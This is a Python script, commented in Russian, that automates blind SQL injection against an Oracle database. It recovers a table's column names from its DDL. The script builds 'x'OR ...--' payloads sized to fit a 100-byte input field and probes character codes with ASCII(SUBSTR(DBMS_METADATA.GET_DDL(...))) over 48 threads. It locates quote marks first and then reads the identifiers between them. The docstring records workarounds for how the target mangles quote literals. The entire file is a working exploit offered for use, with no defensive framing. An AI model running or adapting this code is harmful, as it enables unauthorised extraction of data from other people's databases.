"""Имена колонок таблицы из её DDL.

Полный DDL читать посимвольно дорого: в нём много символов вне ASCII, и
каждая позиция требует волны проб. Дешевле сначала локализовать кавычки,
а затем читать только между ними.

Кавычка ищется кодом символа: ASCII(SUBSTR(ddl,pos))=34. Прямое сравнение
SUBSTR(ddl,pos,1)='"' не срабатывает — кавычка в литерале искажается, а
INSTR(..., '"') находит её верно. INSTR с диапазоном не помещается в лимит
поля: адрес DDL занимает 68 B, и условие BETWEEN с ним перестаёт влезать в
поле на 100 B.

    python3 tab_ddl_names.py REESTRFL_RN 1000
"""
import json
import os
import sys
import time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import inventory  # noqa: E402
from src_row import truth  # noqa: E402

inventory.GATE.rate = 400.0

PREFIX = "x'OR "
SUFFIX = "--"
LIMIT = 100

QUOTE = 34
CODES = (list(range(65, 91)) + list(range(97, 123)) + list(range(48, 58)) +
         [95, 36, 35, 32, 45, 46, 40, 41, 44])


def payload(cond):
    return PREFIX + cond + SUFFIX


def ddl_inner(table):
    return "(SELECT DBMS_METADATA.GET_DDL('TABLE','%s') FROM DUAL)" % table


def ask(cond):
    if len(payload(cond)) > LIMIT:
        raise ValueError('условие не помещается в лимит поля (%d B)'
                         % len(payload(cond)))
    inventory.GATE.wait()
    return truth(cond)


def find_quotes(inner, maxpos, workers=48):
    """Позиции кавычек: по одной проверке на позицию."""
    def is_quote(pos):
        cond = 'ASCII(SUBSTR(%s,%d)) = %d' % (inner, pos, QUOTE)
        if len(payload(cond)) > LIMIT:
            return pos, False
        inventory.GATE.wait()
        try:
            return pos, truth(cond)
        except Exception:  # noqa: BLE001
            return pos, False

    quotes = []
    with ThreadPoolExecutor(max_workers=workers) as pool:
        for pos, found in pool.map(is_quote, range(1, maxpos + 1)):
            if found:
                quotes.append(pos)
    return quotes


def read_word(inner, first, last, workers=48):
    """Символы между двумя позициями кавычек."""
    def char_at(pos):
        for code in CODES:
            cond = 'ASCII(SUBSTR(%s,%d)) = %d' % (inner, pos, code)
            if len(payload(cond)) > LIMIT:
                return pos, None
            inventory.GATE.wait()
            try:
                if truth(cond):
                    return pos, code
            except Exception:  # noqa: BLE001
                continue
        return pos, None

    word = ''
    with ThreadPoolExecutor(max_workers=workers) as pool:
        for _pos, code in pool.map(char_at, range(first + 1, last)):
            if code is None:
                break
            word += chr(code)
    return word


def main():
    table = sys.argv[1]
    maxpos = int(sys.argv[2]) if len(sys.argv) > 2 else 1000
    inner = ddl_inner(table)

    quotes = find_quotes(inner, maxpos)
    print('кавычек: %s' % quotes, flush=True)

    path = os.path.join(os.path.dirname(os.path.abspath(__file__)), '..', '..',
                        'data', 'grp', 'tab_ddl_names.json')
    out = {
        'table': table,
        'generatedAt': time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime()),
        'quotes': quotes,
        'identifiers': [],
    }

    def save():
        os.makedirs(os.path.dirname(path), exist_ok=True)
        store = {}
        if os.path.exists(path):
            try:
                with open(path, encoding='utf-8') as fh:
                    store = json.load(fh)
            except ValueError:
                store = {}
        store[table] = out
        with open(path, 'w', encoding='utf-8') as fh:
            json.dump(store, fh, ensure_ascii=False, indent=1)

    names = []
    for first, last in zip(quotes[::2], quotes[1::2]):
        if last - first > 40:
            # длинный фрагмент между кавычками — не идентификатор
            # (комментарий или текст ограничения), читать его незачем
            print('пропущен длинный фрагмент %d..%d (%d B)'
                  % (first, last, last - first - 1), flush=True)
            continue
        word = read_word(inner, first, last)
        if word:
            names.append(word)
            out['identifiers'] = names
            save()
            print('%4d..%-4d %r' % (first, last, word), flush=True)
    print('имена: %s' % names, flush=True)
    save()
    print('записано: %s' % path)


if __name__ == '__main__':
    main()
